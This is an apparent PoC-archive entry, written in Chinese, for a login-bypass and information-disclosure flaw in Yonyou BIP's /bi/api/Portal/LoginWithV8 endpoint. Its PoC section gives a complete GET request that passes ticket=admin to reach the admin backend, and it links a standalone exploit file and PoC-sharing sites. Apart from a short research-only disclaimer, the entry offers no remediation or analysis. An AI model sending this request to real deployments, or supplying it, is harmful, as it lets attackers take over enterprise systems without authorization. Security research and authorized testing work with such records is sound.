---
title: 用友BIP数据应用服务 /bi/api/Portal/LoginWithV8 信息泄露漏洞
cve: ''
severity: 高危
type: 信息泄露
vendor: 用友
product: 用友BIP
published: '2025-11-28'
poc: Public
language: http
source: https://gobysec.net/updates#Yonyou
biupoc_url: https://poc.biu.life/ti/3Vhg7i7LSh2xR_IuTteQ1p3Ubz1DZWXQ4n3HT0JCwmxiubzo-NYVRwBQpdMwh18oHYjB-FfXT7VlFy8CAhY52Fg1-665ZfLHK2ZCAOM9J0bbxJblvApbdfgFT5oBWOrubgDBoQ
references:
- https://www.gm7.org/archives/41188
- https://cn-sec.com/archives/4796916.html
- https://security.zone.ci/secarticles/wx/498513.html
- https://www.gm7.org/archives/33874
- https://zone.ci/secarticles/wx/489116.html
- https://www.ddpoc.com/DVB-2025-10340.html
- https://cn-sec.com/archives/4940544.html
- https://zone.ci/secarticles/wx/498513.html
---

# 用友BIP数据应用服务 /bi/api/Portal/LoginWithV8 信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3Vhg7i7LSh2xR_IuTteQ1p3Ubz1DZWXQ4n3HT0JCwmxiubzo-NYVRwBQpdMwh18oHYjB-FfXT7VlFy8CAhY52Fg1-665ZfLHK2ZCAOM9J0bbxJblvApbdfgFT5oBWOrubgDBoQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：信息泄露
- **影响产品**：用友BIP
- **收录日期**：2025-11-28
- **PoC 状态**：Public

## 描述

用友BIP数据应用服务存在一个信息泄露漏洞，攻击者可以通过特制请求获取敏感信息，达到登录绕过，直接进入后台的目的。

## PoC

```http
GET /bi/api/Portal/LoginWithV8/?ticket=admin HTTP/1.1
```

独立文件：[`pocs/2025/2025_用友bip数据应用服务-bi-api-portal-loginwithv8-信息泄露漏洞.http`](../../pocs/2025/2025_用友bip数据应用服务-bi-api-portal-loginwithv8-信息泄露漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Yonyou
- https://www.gm7.org/archives/41188
- https://cn-sec.com/archives/4796916.html
- https://security.zone.ci/secarticles/wx/498513.html
- https://www.gm7.org/archives/33874
- https://zone.ci/secarticles/wx/489116.html
- https://www.ddpoc.com/DVB-2025-10340.html
- https://cn-sec.com/archives/4940544.html
- https://zone.ci/secarticles/wx/498513.html
